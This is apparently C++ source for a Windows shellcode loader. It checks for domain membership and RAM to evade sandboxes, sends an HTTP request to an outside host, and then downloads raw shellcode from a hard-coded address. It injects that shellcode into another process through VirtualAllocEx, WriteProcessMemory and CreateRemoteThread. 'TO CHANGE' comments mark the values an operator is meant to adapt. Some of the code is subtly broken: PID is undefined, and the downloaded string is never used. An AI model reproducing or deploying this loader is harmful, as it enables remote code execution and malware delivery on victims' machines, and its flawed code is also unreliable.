#include <windows.h>
#include <iostream>
#include <urlmon.h>
#include <string>
#include <lm.h>
#include <winhttp.h>

#pragma comment(lib, "urlmon.lib")
#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "winhttp.lib")

using namespace std;

int downloadAndExecute() {
	HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, PID);
	const char *url = "http://192.168.56.1:8080/index.raw";		// TO CHANGE
	IStream *stream;
	int shellcodeSize = 510;		// TO CHANGE
	char buff[510];					// TO CHANGE
	unsigned long bytesRead;
	string s;

	SIZE_T dwSize = 510;			// TO CHANGE
	SIZE_T bytesOut;

	URLOpenBlockingStream(0, url, &stream, 0, 0);
	while (true) {
		stream->Read(buff, 510, &bytesRead);		// TO CHANGE
		if (bytesRead == 0U) {
			break;
		}
		s.append(buff, bytesRead);
	}
	LPVOID memAddr;
	memAddr = VirtualAllocEx(hProcess, NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

	if (memAddr == NULL)
		cout << "Error VirtualAllocEx" << endl;

	if (WriteProcessMemory(hProcess, memAddr, buff, dwSize, &bytesOut) == 0) {
		cout << "Error WriteProcessMemory: " << GetLastError() << endl;
	}

	if (CreateRemoteThread(hProcess, NULL, dwSize, (LPTHREAD_START_ROUTINE) memAddr, 0, 0, 0) == NULL) {
		cout << "Error CreateRemoteThread" << endl;
	} 

	stream->Release();
	return 0;
}

BOOL isInDomain() {
	LPCWSTR dcName;
	if (NetGetDCName(NULL, NULL, (LPBYTE *) &dcName) == NERR_Success) {
		return TRUE;
	} else {
		return FALSE;
	}
}

BOOL hasEnoughRAM() {
	MEMORYSTATUSEX statex;
	statex.dwLength = sizeof(statex);
	GlobalMemoryStatusEx(&statex);
	if (statex.ullTotalPhys / 1024 / 1024 / 1024 > 1.0) {
		return TRUE;
	} else {
		return FALSE;
	}
}

void outboundHttp() {
    HINTERNET hSession = WinHttpOpen(L"SimpleHTTP/1.0",
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME,
                                     WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) {
        std::cerr << "WinHttpOpen failed: " << GetLastError() << std::endl;
        return;
    }

    HINTERNET hConnect = WinHttpConnect(hSession, L"10.10.10.10", 80, 0);
    if (!hConnect) {
        std::cerr << "WinHttpConnect failed: " << GetLastError() << std::endl;
        WinHttpCloseHandle(hSession);
        return;
    }

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", L"/",
                                            NULL, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!hRequest) {
        std::cerr << "WinHttpOpenRequest failed: " << GetLastError() << std::endl;
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return;
    }

    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        std::cerr << "WinHttpSendRequest failed: " << GetLastError() << std::endl;
    } else if (!WinHttpReceiveResponse(hRequest, NULL)) {
        std::cerr << "WinHttpReceiveResponse failed: " << GetLastError() << std::endl;
    } else {
        std::cout << "HTTP request sent successfully!" << std::endl;
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
}


int main() {
	if (isInDomain() && hasEnoughRAM()){
		outboundHttp();
		Sleep(100000);

		cout << "Download & exec" << endl;
		downloadAndExecute();
	} else {
		
		Sleep(100000);
		cout << "Sandboxed" << endl;
	}

	return 0;
}